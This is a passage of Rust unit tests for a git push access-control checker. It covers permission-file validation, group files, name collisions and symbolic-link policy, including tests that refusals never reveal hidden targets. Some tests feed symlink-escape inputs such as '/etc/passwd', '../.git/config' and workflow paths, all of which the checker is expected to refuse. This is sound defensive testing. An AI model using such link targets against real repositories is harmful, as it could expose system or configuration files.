            "unknown group \"fantome\""
        );
        assert_eq!(msg("version: 1\ngrants: {}\n"), "version must be 2");
        // A folder that doesn't inherit names its own admin: repository admins don't see inside.
        assert_eq!(msg("version: 2\ninherit: false\n"), NO_LOCAL_ADMIN);
        assert_eq!(
            msg("version: 2\ninherit: false\ngrants:\n  \"@managers\": read\n"),
            NO_LOCAL_ADMIN
        );
        assert_eq!(
            msg("version: 2\ninherit: yes\n"),
            "inherit must be true or false"
        );
        assert_eq!(
            msg("version: 2\ngrants:\n"),
            "grants must be a mapping (write grants: {} to grant none)"
        );
        assert_eq!(
            msg("version: 2\ngrants: &grants\n  alice: admin\n"),
            "YAML anchors, aliases, and tags are not allowed"
        );
        assert_eq!(
            msg("version: 2\ngrants:\n  alice: *grants\n"),
            "YAML anchors, aliases, and tags are not allowed"
        );
        assert_eq!(
            msg("version: 2\ngrants:\n  Bob: read\n"),
            "invalid principal \"Bob\" (lowercase only)"
        );
        assert!(msg("version: 2\ngrants: {}\ngrants: {}\n").contains("grants"));
        assert!(push(
            "version: 2\ninherit: true\ngrants:\n  \"@all\": read\n  \"@dev\": write\n  alice: admin\n"
        )
        .is_empty());
        // Below the root, inherit is written out.
        assert_eq!(
            msg("version: 2\ngrants:\n  \"@all\": read\n  alice: admin\n"),
            NO_INHERIT
        );
        // Too big.
        let ctx = PushContext {
            user: "alice",
            base: &f.acl,
            base_rights: &f.rights,
            upstream_paths: &f.paths,
            max_file_bytes: 1 << 30,
        };
        let big = Change {
            path: "dev/.permissions".into(),
            old: None,
            new: Some(Entry {
                mode: 0o100644,
                oid: "b".into(),
                size: 65_537,
                text: None,
            }),
        };
        let r = check_push(&ctx, &[commit(vec![big])]);
        assert_eq!(
            render_refusals(&r),
            vec!["git-acl: denied: dev/.permissions: format: permission file is 65537 bytes, limit 65536 bytes"]
        );
        let exactly_at_limit = "version: 2\ninherit: true\ngrants:\n  alice: admin\n";
        let mut at_limit = exactly_at_limit.to_string();
        at_limit.push_str(&"#".repeat(MAX_RIGHTS_FILE_BYTES as usize - at_limit.len()));
        assert_eq!(at_limit.len(), MAX_RIGHTS_FILE_BYTES as usize);
        let at_limit_refusals = check_push(
            &ctx,
            &[commit(vec![modify_text("dev/.permissions", &at_limit)])],
        );
        assert!(at_limit_refusals.is_empty(), "{at_limit_refusals:?}");
        // M13: non-admin, broken YAML: unauthorized only.
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![modify_text("rh/.permissions", "version: [")])]
            ),
            one("rh/.permissions", Unauthorized)
        );
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![add_text(
                    "rh/direction/.permissions",
                    "version: ["
                )])]
            ),
            one("rh/direction/.permissions", Unauthorized)
        );
    }

    #[test]
    fn yaml_scalar_uses_canonical_yaml_serialization() {
        assert_eq!(yaml_scalar(&Value::String("read".into())), "read");
        assert_eq!(yaml_scalar(&Value::Bool(true)), "true");
        assert_eq!(
            yaml_scalar(&Value::Sequence(vec![
                Value::String("read".into()),
                Value::String("write".into()),
            ])),
            "- read\n- write"
        );
    }

    #[test]
    fn org_files() {
        let f = fx();
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![modify_text(
                ".org/groups/rh.yaml",
                "version: 1\nmembers:\n  - carole\n  - claire\n  - julien\n"
            )])]
        )
        .is_empty());
        assert_eq!(
            check(
                &f,
                "carole",
                vec![commit(vec![modify_text(
                    ".org/groups/rh.yaml",
                    "version: 1\nmembers: []\n"
                )])]
            ),
            one(".org/groups/rh.yaml", Unauthorized)
        );
        assert_eq!(
            lines(&f, "antoine", vec![commit(vec![modify_text(".org/users.yaml", "version: 2\nusers: {}\n")])]),
            vec!["git-acl: denied: .org/users.yaml: format: .org/groups/dev.yaml: \"alice\" missing from .org/users.yaml"]
        );
        assert_eq!(
            lines(
                &f,
                "antoine",
                vec![commit(vec![add_text(".org/notes.md", "x")])]
            ),
            vec!["git-acl: denied: .org/notes.md: format: file not allowed in .org/"]
        );
        assert!(lines(
            &f,
            "antoine",
            vec![commit(vec![add_text(
                ".org/groups/ops.yaml",
                "version: 1\nowners: [a]\n"
            )])]
        )[0]
        .contains("owners"));
        // Group created then used in the same push: accepted; reverse order: refused.
        let g = add_text(
            ".org/groups/marketing.yaml",
            "version: 1\nmembers: [julien]\n",
        );
        let p = modify_text(
            "dev/archives/.permissions",
            "version: 2\ninherit: true\ngrants:\n  \"@marketing\": read\n",
        );
        assert!(check(
            &f,
            "antoine",
            vec![commit(vec![g.clone()]), commit(vec![p.clone()])]
        )
        .is_empty());
        assert_eq!(
            check(&f, "antoine", vec![commit(vec![p]), commit(vec![g])]),
            one("dev/archives/.permissions", Format)
        );
        // Unused group deleted.
        let mut f2 = fx();
        f2.rights.insert(
            ".org/groups/inutile.yaml".into(),
            "version: 1\nmembers: []\n".into(),
        );
        f2.paths.push(".org/groups/inutile.yaml".into());
        assert!(check(
            &f2,
            "antoine",
            vec![commit(vec![del(".org/groups/inutile.yaml", "a")])]
        )
        .is_empty());
        assert_eq!(
            check(
                &f2,
                "carole",
                vec![commit(vec![del(".org/groups/inutile.yaml", "a")])]
            ),
            one(".org/groups/inutile.yaml", Unauthorized)
        );
    }

    #[test]
    fn collisions_with_hidden_and_variants() {
        let f = fx();
        for (u, p) in [
            ("claire", "rh/direction/grille-salaires.md"),
            ("bob", "rh/direction/grille-salaires.md"),
            ("claire", "rh/direction"),
            ("claire", "rh/archives/confidentiel"),
            ("claire", "rh/archives/confidentiel/faux.md"),
            ("alice", "users/bob"),
            ("alice", "users/bob/notes.md"),
            ("claire", "rh/Direction/plan.md"),
            ("claire", "rh/Politique-RH.md"),
            ("claire", "rh/direction/.Permissions"),
        ] {
            assert_eq!(
                check(&f, u, vec![commit(vec![add(p, "x")])]),
                one(p, Unauthorized),
                "{u} {p}"
            );
        }
        assert_eq!(
            lines(&f, "alice", vec![commit(vec![add("dev/.Permissions", "x")])]),
            vec!["git-acl: denied: dev/.Permissions: format: reserved name, only lowercase .permissions is accepted"]
        );
        // Unicode normalization: composed e-acute vs e + combining accent.
        let mut f2 = fx();
        f2.paths.push("dev/r\u{e9}sum\u{e9}.md".into());
        assert_eq!(
            check(
                &f2,
                "bob",
                vec![commit(vec![add("dev/re\u{301}sume\u{301}.md", "x")])]
            ),
            one("dev/re\u{301}sume\u{301}.md", Unauthorized)
        );
        let r = check(
            &f,
            "bob",
            vec![commit(vec![
                add("dev/Brouillon.md", "x"),
                add("dev/brouillon.md", "y"),
            ])],
        );
        assert_eq!(r.len(), 2);
        assert!(r.iter().all(|(_, c)| *c == Format));
        assert!(lines(
            &f,
            "bob",
            vec![
                commit(vec![add("dev/Brouillon.md", "x")]),
                commit(vec![add("dev/brouillon.md", "y")])
            ]
        )[0]
        .contains("format: ambiguous name"));
    }

    /// Fixture whose root `.permissions` allows symbolic links, over an upstream tree that may
    /// already hold some.
    struct Links {
        f: Fx,
        upstream: UpstreamLinks,
    }

    impl Links {
        fn new(existing: &[(&str, &str)]) -> Links {
            let mut f = fx();
            let root = format!("{}symlinks: intra-facet\n", f.rights[".permissions"]);
            f.rights.insert(".permissions".into(), root);
            f.acl =
                Acl::from_files(f.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
            f.paths.extend(existing.iter().map(|(p, _)| p.to_string()));
            let upstream = UpstreamLinks {
                policy: SymlinkPolicy::IntraFacet,
                nodes: existing
                    .iter()
                    .map(|(p, t)| (p.to_string(), Node::Link(Some(t.as_bytes().to_vec()))))
                    .collect(),
            };
            Links { f, upstream }
        }

        fn ctx<'a>(&'a self, user: &'a str) -> PushContext<'a> {
            PushContext {
                user,
                base: &self.f.acl,
                base_rights: &self.f.rights,
                upstream_paths: &self.f.paths,
                max_file_bytes: 1000,
            }
        }

        fn push(&self, user: &str, commits: Vec<PushCommit>) -> Vec<Refusal> {
            check_push_with_links(&self.ctx(user), &commits, Some(&self.upstream))
        }

        /// Refusals as `(path, code, explanation without the commit and help suffix)`.
        fn why(&self, user: &str, changes: Vec<Change>) -> Vec<(String, Code, String)> {
            self.push(user, vec![commit(changes)])
                .into_iter()
                .map(|r| (r.path, r.code, r.explanation))
                .collect()
        }
    }

    fn link(path: &str, target: &str) -> Change {
        let mut c = add_text(path, target);
        c.new.as_mut().unwrap().mode = MODE_SYMLINK;
        c
    }
    fn relink(path: &str, target: &str) -> Change {
        let mut c = link(path, target);
        c.old = c.new.clone();
        c
    }

    #[test]
    fn symlink_refusal_is_unchanged_without_the_opt_in() {
        let mut l = Links::new(&[]);
        let f = fx();
        let forbid = |line: &str| {
            let mut rights = f.rights.clone();
            let root = format!("{}{line}", rights[".permissions"]);
            rights.insert(".permissions".into(), root);
            rights
        };
        let push = |l: &Links, links: Option<&UpstreamLinks>| {
            check_push_with_links(
                &l.ctx("bob"),
                &[commit(vec![link("dev/lien", "notes.md")])],
                links,
            )
        };
        let expected = vec![Refusal::with(
            "dev/lien",
            Format,
            "symlinks and submodules are not allowed",
        )];
        // The opt-in without the upstream links: the caller cannot check them, so none passes.
        assert_eq!(push(&l, None), expected);
        for line in ["", "symlinks: forbid\n"] {
            l.f.rights = forbid(line);
            l.f.acl =
                Acl::from_files(l.f.rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
            assert_eq!(push(&l, Some(&l.upstream)), expected);
            assert_eq!(push(&l, None), expected);
        }
    }

    #[test]
    fn symlink_opt_in_is_read_from_the_root_only() {
        let l = Links::new(&[]);
        let dev = format!("{}symlinks: intra-facet\n", l.f.rights["dev/.permissions"]);
        let r = l.why("alice", vec![modify_text("dev/.permissions", &dev)]);
        assert_eq!(r.len(), 1, "{r:?}");
        assert_eq!((r[0].0.as_str(), r[0].1), ("dev/.permissions", Format));
        assert!(r[0].2.contains("only allowed in the root"), "{r:?}");
        for (value, ok) in [
            ("intra-facet", true),
            ("forbid", true),
            ("yes", false),
            ("null", false),
            ("", false),
            ("[forbid]", false),
        ] {
            let root = format!("{}symlinks: {value}\n", fx().rights[".permissions"]);
            let r = l.why("antoine", vec![modify_text(".permissions", &root)]);
            assert_eq!(r.is_empty(), ok, "{value}: {r:?}");
        }
    }

    #[test]
    fn symlink_in_the_same_push_as_the_opt_in() {
        let f = fx();
        let root = format!("{}symlinks: intra-facet\n", f.rights[".permissions"]);
        let on = || commit(vec![modify_text(".permissions", &root)]);
        let add = || commit(vec![link("lien", "README.md")]);
        let l = Links {
            f,
            upstream: UpstreamLinks::default(),
        };
        assert_eq!(l.push("antoine", vec![on(), add()]), vec![]);
        assert_eq!(l.push("antoine", vec![add(), on()]).len(), 1);
        let both = commit(vec![
            modify_text(".permissions", &root),
            link("lien", "README.md"),
        ]);
        assert_eq!(l.push("antoine", vec![both]), vec![]);
    }

    #[test]
    fn symlink_chains_within_the_depth_are_accepted() {
        let l = Links::new(&[("dev/upstream", "notes.md")]);
        assert_eq!(l.why("bob", vec![link("dev/lien", "notes.md")]), vec![]);
        assert_eq!(l.why("bob", vec![link("dev/lien", "upstream")]), vec![]);
        assert_eq!(
            l.why("bob", vec![link("dev/sous-dossier/l", "../../README.md")]),
            vec![]
        );
        // Target added by the same commit, then a chain of exactly eight links.
        let mut changes = vec![add("dev/new.md", "x"), link("dev/l1", "new.md")];
        for i in 2..=8 {
            changes.push(link(&format!("dev/l{i}"), &format!("l{}", i - 1)));
        }
        assert_eq!(l.why("bob", changes.clone()), vec![]);
        changes.push(link("dev/l9", "l8"));
        let r = l.why("bob", changes);
        assert_eq!(r.len(), 1, "{r:?}");
        assert_eq!(r[0].0, "dev/l9");
        assert!(r[0].2.starts_with(UNUSABLE_TARGET));
    }

    #[test]
    fn symlink_targets_outside_the_contract_are_refused() {
        let l = Links::new(&[]);
        for (target, why) in [
            ("../../x", "leaves the repository"),
            ("/etc/passwd", "must be relative"),
            ("a\0b", "control character"),
            ("a\nb", "control character"),
            ("../.git/config", ".git"),
            ("../.GIT/config", ".git"),
            ("../.Git/config", ".git"),
            ("../.org/users.yaml", "permissions"),
            (".permissions", "permissions"),
            ("../.gitfacet/ci.yaml", "permissions"),
            ("../.github/workflows/ci.yml", "permissions"),
            ("", "is empty"),
        ] {
            let r = l.why("bob", vec![link("dev/lien", target)]);
            assert_eq!(r.len(), 1, "{target:?}: {r:?}");
            assert_eq!((r[0].0.as_str(), r[0].1), ("dev/lien", Format));
            assert!(r[0].2.contains(why), "{target:?}: {r:?}");
        }
        let mut long = link("dev/lien", "x");
        long.new.as_mut().unwrap().size = 4097;
        long.new.as_mut().unwrap().text = None;
        assert!(l.why("bob", vec![long])[0].2.contains("longer"));
        let mut binary = link("dev/lien", "x");
        binary.new.as_mut().unwrap().text = None;
        assert!(l.why("bob", vec![binary])[0].2.contains("UTF-8"));
        // A policy path is never a link itself.
        let r = l.why("alice", vec![link("dev/x/.permissions", "../notes.md")]);
        assert!(r.iter().any(|r| r.2.starts_with(NO_SPECIAL_FILES)), "{r:?}");
        // Submodules stay refused.
        let mut module = add("dev/sm", "x");
        module.new.as_mut().unwrap().mode = MODE_GITLINK;
        assert!(l.why("bob", vec![module])[0]
            .2
            .starts_with(NO_SPECIAL_FILES));
    }

    #[test]
    fn symlink_refusal_never_tells_a_hidden_target_from_a_missing_one() {
        let mut l = Links::new(&[("rh/direction/link", "grille-salaires.md")]);
        l.upstream.nodes.insert("dev/module".into(), Node::Other);
        l.f.paths.push("dev/module".into());
        let refusal = |target: &str| {
            let r = l.why("bob", vec![link("dev/lien", target)]);
            assert_eq!(r.len(), 1, "{target}: {r:?}");
            (r[0].0.clone(), r[0].1, r[0].2.clone())
        };
        let missing = refusal("nope.md");
        assert_eq!(missing.1, Format);
        for target in [
            "../rh/direction/grille-salaires.md",
            "../rh/direction/link",
            "../rh/direction/nope.md",
            "../rh/direction",
            "../rh/politique-rh.md/x",
            "archives",
            "../rh",
            "../dev",
            "module",
            "lien",
        ] {
            assert_eq!(refusal(target), missing, "{target}");
        }
        let cycle = l.why("bob", vec![link("dev/a", "b"), link("dev/b", "a")]);
        assert_eq!(cycle.len(), 2, "{cycle:?}");
        assert!(cycle.iter().all(|r| r.2 == missing.2));
    }

    #[test]
    fn symlink_to_a_folder_of_the_same_readers_is_accepted() {
        let mut l = Links::new(&[]);
        let inside = |path: &str| format!(".agents/skills/openspec{path}");
        l.f.paths
            .extend([inside("/SKILL.md"), inside("/references/deep/a.md")]);
        let skill = link(".claude/skills/openspec", "../../.agents/skills/openspec");
        assert_eq!(l.why("antoine", vec![skill]), vec![]);
        assert_eq!(l.why("bob", vec![link("dev/lien", "sous-dossier")]), vec![]);
        // The folder comes in the same commit, or in the one before.
        let new = || link("dev/lien", "nouveau/x");
        assert_eq!(
            l.why("bob", vec![new(), add("dev/nouveau/x/y/f.md", "n")]),
            vec![]
        );
        let folder_first = vec![
            commit(vec![add("dev/nouveau/x/y/f.md", "n")]),
            commit(vec![new()]),
        ];
        assert_eq!(l.push("bob", folder_first), vec![]);
        assert_eq!(l.push("bob", vec![commit(vec![new()])]).len(), 1);
    }

    #[test]
    fn symlink_to_an_unusable_folder_gets_the_answer_of_a_missing_one() {
        let mut l = Links::new(&[
            ("dev/vers-dossier", "sous-dossier"),
            ("dev/avec-lien/lien", "../notes.md"),
            ("dev/avec-module/f/module", "x"),
        ]);
        l.upstream
            .nodes
            .insert("dev/avec-module/f/module".into(), Node::Other);
        l.f.paths.extend(
            [
                "dev/avec-lien/f.md",
                "dev/avec-module/f.md",
                "dev/ci/.gitfacet/ci.yaml",
                "dev/ci/f.md",
            ]
            .map(String::from),
        );
        let refusal = |user: &str, link: Change| {
            let path = link.path.clone();
            let r = l.why(user, vec![link]);
            assert_eq!(r.len(), 1, "{path}: {r:?}");
            assert_eq!((r[0].0.as_str(), r[0].1), (path.as_str(), Format));
            r[0].2.clone()
        };
        let missing = refusal("bob", link("dev/lien", "nope"));
        assert!(missing.starts_with(UNUSABLE_TARGET));
        for target in [
            // Its own rules, though the readers are the same.
            "archives",
            // Restricted folders below, at any depth, and other readers.
            "../rh",
            "../rh/archives",
            "../rh/direction",
            "../juridique",
            // The folder that holds the link, and the root's own content.
            "../dev",
            "avec-lien",
            "avec-module",
            "ci",
            // A link to a link to a folder, and a path through such a link.
            "vers-dossier",
            "vers-dossier/guide.md",
        ] {
            assert_eq!(
                refusal("bob", link("dev/lien", target)),
                missing,
                "{target}"
            );
        }
        // carole reads all of rh/direction, so do not the other readers of rh/.
        assert_eq!(
            refusal("carole", link("rh/lien", "direction/annonce-publique")),
            missing
        );
        // Stricter than for a file: every reader of the link reads the folder, but it has more.
        assert_eq!(
            refusal("alice", link("users/alice/lien", "../../company-brain")),
            missing
        );
        assert_eq!(
            refusal("alice", link("users/alice/lien", "../../dev/sous-dossier")),
            missing
        );
        assert_eq!(
            l.why(
                "alice",
                vec![link("users/alice/lien", "../../dev/sous-dossier/guide.md")]
            ),
            vec![]
        );
        assert!(refusal("bob", link("dev/lien", "../.org")).contains(".org"));
        // Two folders that hold a link to each other.
        let mutual = l.why(
            "bob",
            vec![
                add("dev/a/f", "n"),
                add("dev/b/f", "n"),
                link("dev/a/b", "../b"),
                link("dev/b/a", "../a"),
            ],
        );
        assert_eq!(mutual.len(), 2, "{mutual:?}");
        assert!(mutual.iter().all(|r| r.2 == missing));
    }

    #[test]
    fn symlink_to_a_folder_broken_by_its_content_is_refused() {
        let l = Links::new(&[("dev/lien", "sous-dossier")]);
        let inside = |path: &str| format!("dev/sous-dossier/{path}");
        let closed = "version: 2\ninherit: false\ngrants:\n  alice: admin\n";
        for change in [
            add_text(&inside(".permissions"), closed),
            add_text(&inside("x/.permissions"), closed),
            add_text(&inside(".permissions"), "version: 2\ninherit: true\n"),
            link(&inside("x/lien"), "../guide.md"),
            del(&inside("guide.md"), "o"),
        ] {
            let path = change.path.clone();
            let r = l.why("alice", vec![change.clone()]);
            assert_eq!(r.len(), 1, "{path}: {r:?}");
            assert_eq!((r[0].0.as_str(), r[0].1), (path.as_str(), Format));
            assert!(r[0].2.contains("breaks the symbolic link \"dev/lien\""));
            // Once the link is removed, it is fine.
            let removed_first = vec![commit(vec![del("dev/lien", "l")]), commit(vec![change])];
            assert_eq!(l.push("alice", removed_first), vec![]);
        }
        // Ordinary changes in the folder are free.
        for changes in [
            vec![modify(&inside("guide.md"))],
            vec![add(&inside("x/y.md"), "n")],
            vec![del(&inside("guide.md"), "o"), add(&inside("z.md"), "o")],
        ] {
            assert_eq!(l.why("bob", changes.clone()), vec![], "{changes:?}");
        }
        // Narrowing the link alone also ends the equality.
        let mut l = Links::new(&[("dev/lien", "../docs")]);
        l.f.paths.push("docs/f.md".into());
        let r = l.why("alice", vec![modify_text("dev/.permissions", closed)]);
        assert_eq!(r.len(), 1, "{r:?}");
        assert_eq!((r[0].0.as_str(), r[0].1), ("dev/.permissions", Format));
        assert!(r[0].2.contains("\"dev/lien\""), "{r:?}");
    }

    #[test]
    fn symlink_to_a_folder_is_masked_unless_the_pusher_reads_all_of_it() {
        let l = Links::new(&[("dev/lien", "sous-dossier"), ("dev/partiel", "../rh")]);
        for changes in alterations("dev/lien") {
            assert_eq!(l.why("bob", changes.clone()), vec![], "{changes:?}");
        }
        // bob reads rh/ but not all of it; carole does, yet the folder has rules of its own.
        for changes in alterations("dev/partiel") {
            let refused = l.why("bob", changes.clone());
            assert_eq!(refused.len(), changes.len(), "{refused:?}");
            assert!(refused.iter().all(|r| r.1 == Unauthorized), "{refused:?}");
        }
        assert_eq!(
            l.why("antoine", vec![del("dev/partiel", "l")])
                .into_iter()
                .map(|r| (r.0, r.1))
                .collect::<Vec<_>>(),
            one("dev/partiel", Unauthorized)
        );
    }

    #[test]
    fn symlink_to_a_folder_on_a_side_branch_obeys_the_rules_of_main() {
        let l = Links::new(&[]);
        let push = |paths: &[String], target: &str| {
            let visible = paths
                .iter()
                .map(String::as_str)
                .filter(|p| l.f.acl.file_role("bob", p).is_some())
                .collect();
            check_branch_push_with_links(
                &l.ctx("bob"),
                &[commit(vec![link("dev/lien", target)])],
                "refs/heads/topic",
                paths,
                &visible,
                Some(&l.upstream),
            )
        };
        assert_eq!(push(&l.f.paths, "sous-dossier"), vec![]);
        let missing = push(&l.f.paths, "nope");
        assert_eq!(missing.len(), 1);
        // The branch started before these folders had rules: main still has them.
        let mut old = l.f.paths.clone();
        old.retain(|p| !p.ends_with(".permissions") || p == ".permissions");
        assert_eq!(push(&old, "sous-dossier"), vec![]);
        assert_eq!(push(&old, "archives"), missing);
        // Only visible files are left of rh/ on this branch.
        old.retain(|p| !p.starts_with("rh/direction") && !p.contains("confidentiel"));
        assert_eq!(push(&old, "../rh"), missing);
    }

    #[test]
    fn symlink_audience_covers_readers_the_pusher_is_not() {
        // carole reads both files; most readers of rh/ do not read rh/direction/.
        let l = Links::new(&[]);
        let r = l.why(
            "carole",
            vec![link("rh/lien", "direction/grille-salaires.md")],
        );
        assert_eq!(r.len(), 1, "{r:?}");
        assert_eq!((r[0].0.as_str(), r[0].1), ("rh/lien", Format));
        assert!(r[0].2.starts_with(UNUSABLE_TARGET));
        // The other way round, every reader of the link reads its target.
        assert_eq!(
            l.why(
                "carole",
                vec![link("rh/direction/lien", "../politique-rh.md")]
            ),
            vec![]
        );
    }

    #[test]
    fn symlink_broken_by_a_visible_change_is_refused() {
        let l = Links::new(&[("dev/lien", "notes.md"), ("dev/outer", "lien")]);
        for changes in [
            vec![del("dev/notes.md", "o")],
            vec![del("dev/notes.md", "o"), add("dev/moved.md", "o")],
        ] {
            let r = l.why("bob", changes);
            assert_eq!(r.len(), 1, "{r:?}");
            assert_eq!((r[0].0.as_str(), r[0].1), ("dev/notes.md", Format));
            assert!(r[0].2.contains("breaks the symbolic link \"dev/"), "{r:?}");
        }
        // Moving the target with its links, or removing the links, is fine.
        let moved = vec![
            del("dev/notes.md", "o"),
            add("dev/moved.md", "o"),
            relink("dev/lien", "moved.md"),
        ];
        assert_eq!(l.why("bob", moved), vec![]);
        let removed = vec![
            del("dev/notes.md", "o"),
            del("dev/lien", "l"),
            del("dev/outer", "l"),
        ];
        assert_eq!(l.why("bob", removed), vec![]);
        // An edit of the target is not a move.
        assert_eq!(l.why("bob", vec![modify("dev/notes.md")]), vec![]);
    }

    #[test]
    fn symlink_broken_by_narrowing_is_refused_to_its_reader() {
        let l = Links::new(&[("lien", "dev/notes.md")]);
        let closed = "version: 2\ninherit: false\ngrants:\n  alice: admin\n";
        let r = l.why("alice", vec![modify_text("dev/.permissions", closed)]);
        assert_eq!(r.len(), 1, "{r:?}");
        assert_eq!((r[0].0.as_str(), r[0].1), ("dev/.permissions", Format));
        assert!(r[0].2.contains("\"lien\""), "{r:?}");
    }

    #[test]
    fn symlink_hidden_from_the_pusher_is_never_mentioned() {
        // bob may delete dev/notes.md and cannot read alice's link to it.
        let l = Links::new(&[("users/alice/lien", "../../dev/notes.md")]);
        assert_eq!(l.why("bob", vec![del("dev/notes.md", "o")]), vec![]);
        assert_eq!(l.why("alice", vec![del("dev/notes.md", "o")]).len(), 1);
    }

    #[test]
    fn symlink_masked_in_the_facet_cannot_be_overwritten() {
        // Broken upstream, so no facet shows it: the pusher only sees a free name.
        let l = Links::new(&[("dev/x/masked", "nope")]);
        for change in [
            add("dev/x/masked", "n"),
            link("dev/x/masked", "../notes.md"),
            add("dev/x/masked/f", "n"),
            add("dev/x", "n"),
        ] {
            let path = change.path.clone();
            assert_eq!(
                l.why("bob", vec![change])
                    .into_iter()
                    .map(|r| (r.0, r.1))
                    .collect::<Vec<_>>(),
                one(&path, Unauthorized)
            );
        }
        assert_eq!(l.why("bob", vec![add("dev/x/other", "n")]), vec![]);
    }

    /// Every way to alter the link at `path` when the diff base holds it, as in a pull request.
    fn alterations(path: &str) -> Vec<Vec<Change>> {
        let child = format!("{path}/f");
        let mut file = relink(path, "x");
        file.new = add(path, "n").new;
        vec![
            vec![file],
            vec![relink(path, "./notes.md")],
            vec![del(path, "l")],
            vec![del(path, "l"), add(&child, "n")],
        ]
    }

    #[test]
    fn symlink_masked_from_the_pusher_is_never_altered_even_when_the_diff_shows_it() {
        // The target is hidden from bob, then the link is broken for everyone.
        let shared = Links::new(&[
            ("dev/hidden", "../rh/direction/grille-salaires.md"),
            ("dev/broken", "nope"),
        ]);
        // Without the opt-in, even a well-formed link is masked, for an administrator too.
        let mut forbid = Links::new(&[("dev/lien", "notes.md")]);
        let f = fx();
        (forbid.f.rights, forbid.f.acl) = (f.rights, f.acl);
        forbid.upstream.policy = SymlinkPolicy::Forbid;
        for (l, user, path) in [
            (&shared, "bob", "dev/hidden"),
            (&shared, "bob", "dev/broken"),
            (&forbid, "bob", "dev/lien"),
            (&forbid, "antoine", "dev/lien"),
        ] {
            for changes in alterations(path) {
                let expected: Vec<_> = changes
                    .iter()
                    .map(|c| (c.path.clone(), Unauthorized))
                    .collect();
                let refused: Vec<_> = l
                    .why(user, changes.clone())
                    .into_iter()
                    .map(|r| (r.0, r.1))
                    .collect();
                assert_eq!(refused, expected, "{user} {changes:?}");
            }
            // A folder of the link cannot become a file either.
            let r = l.why(user, vec![del(path, "l"), add("dev", "n")]);
            assert_eq!(r.len(), 2, "{user} {path}: {r:?}");
        }
        // Turning links off does not hide, within the push, those the pusher already had.
        let l = Links::new(&[("dev/lien", "notes.md")]);
        let off = commit(vec![modify_text(
            ".permissions",
            &fx().rights[".permissions"],
        )]);
        let clean = commit(vec![del("dev/lien", "l")]);
        assert_eq!(l.push("antoine", vec![off, clean]), vec![]);
    }

    #[test]
    fn symlink_shown_to_the_pusher_can_be_altered() {
        let l = Links::new(&[
            ("dev/lien", "notes.md"),
            ("rh/lien", "direction/grille-salaires.md"),
        ]);
        for changes in alterations("dev/lien") {
            assert_eq!(l.why("bob", changes.clone()), vec![], "{changes:?}");
        }
        // Not every reader of rh/lien reads its target, so most facets mask it. The facet of
        // carole shows it, so carole can repair or remove it.
        assert_eq!(l.why("carole", vec![del("rh/lien", "l")]), vec![]);
        assert_eq!(
            l.why("carole", vec![relink("rh/lien", "politique-rh.md")]),
            vec![]
        );
    }

    #[test]
    fn symlink_on_a_side_branch_is_masked_when_the_pusher_does_not_see_it() {
        let l = Links::new(&[("dev/lien", "notes.md")]);
        for seen in [true, false] {
            let visible: BTreeSet<&str> =
                l.f.paths
                    .iter()
                    .map(String::as_str)
                    .filter(|p| l.f.acl.file_role("bob", p).is_some() && (seen || *p != "dev/lien"))
                    .collect();
            for changes in alterations("dev/lien") {
                let refused = check_branch_push_with_links(
                    &l.ctx("bob"),
                    &[commit(changes.clone())],
                    "refs/heads/topic",
                    &l.f.paths,
                    &visible,
                    Some(&l.upstream),
                );
                assert_eq!(refused.is_empty(), seen, "{changes:?}: {refused:?}");
            }
        }
    }

    #[test]
    fn symlink_on_a_side_branch_needs_both_policies() {
        let mut l = Links::new(&[]);
        let visible: BTreeSet<&str> =
            l.f.paths
                .iter()
                .map(String::as_str)
                .filter(|p| l.f.acl.file_role("bob", p).is_some() && *p != "dev/choix-tech.md")
                .collect();
        let visible: BTreeSet<String> = visible.into_iter().map(String::from).collect();
        let push = |l: &Links, target: &str, links: bool| {
            let visible = visible.iter().map(String::as_str).collect();
            check_branch_push_with_links(
                &l.ctx("bob"),
                &[commit(vec![link("dev/lien", target)])],
                "refs/heads/topic",
                &l.f.paths,
                &visible,
                links.then_some(&l.upstream),
            )
        };
        assert_eq!(push(&l, "notes.md", true), vec![]);
        // Kept out of the caller's branch view by its history: same answer as a missing file.
        let masked = push(&l, "choix-tech.md", true);
        assert_eq!(masked.len(), 1);
        assert_eq!(masked, push(&l, "nope.md", true));
        assert_eq!(push(&l, "notes.md", false).len(), 1);
        l.upstream.policy = SymlinkPolicy::Forbid;
        assert_eq!(push(&l, "notes.md", true).len(), 1);
    }

    #[test]
    fn symlinks_submodules_and_size() {
        let f = fx();
        let mut l = add("dev/lien", "x");
        l.new.as_mut().unwrap().mode = MODE_SYMLINK;
        assert_eq!(
            check(&f, "bob", vec![commit(vec![l])]),
            one("dev/lien", Format)
        );
        let mut sm = add("dev/sm", "x");
        sm.new.as_mut().unwrap().mode = MODE_GITLINK;
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![add(".gitmodules", "y"), sm.clone()])]
            ),
            vec![
                (".gitmodules".to_string(), Unauthorized),
                ("dev/sm".to_string(), Format)
            ]
        );
        let mut big = add("dev/demo.mp4", "x");
        big.new.as_mut().unwrap().size = 1001;
        assert_eq!(
            check(&f, "bob", vec![commit(vec![big.clone()])]),
            one("dev/demo.mp4", FileTooLarge)
        );
        let mut hidden_big = add("rh/direction/demo.mp4", "x");
        hidden_big.new.as_mut().unwrap().size = 1001;
        assert_eq!(
            check(&f, "bob", vec![commit(vec![hidden_big])]),
            one("rh/direction/demo.mp4", Unauthorized)
        );
    }

    #[test]
    fn github_workflows_require_repository_admin_for_all_changes() {
        let mut rights = rights();
        rights.insert(
            ".github/.permissions".into(),
            "version: 2\ngrants:\n  bob: write\n  alice: admin\n".into(),
        );
        let acl = Acl::from_files(rights.iter().map(|(p, t)| (p.as_str(), t.as_str()))).unwrap();
        let mut paths: Vec<String> = rights.keys().cloned().collect();
        paths.extend([".github/README.md", ".github/workflows/ci.yml"].map(String::from));
        let f = Fx { rights, acl, paths };

        for change in [
            add_text(".github/workflows/ci.yml", "workflow"),
            modify(".github/workflows/ci.yml"),
            del(".github/workflows/ci.yml", "old"),
        ] {
            assert_eq!(
                check(&f, "bob", vec![commit(vec![change])]),
                one(".github/workflows/ci.yml", Unauthorized)
            );
        }
        // Both sides of a rename are checked, whether it enters or leaves the governed tree.
        assert_eq!(
            check(
                &f,
                "bob",
                vec![commit(vec![
                    del(".github/README.md", "old"),
                    add_text(".github/workflows/ci.yml", "workflow"),
                ])]
            ),
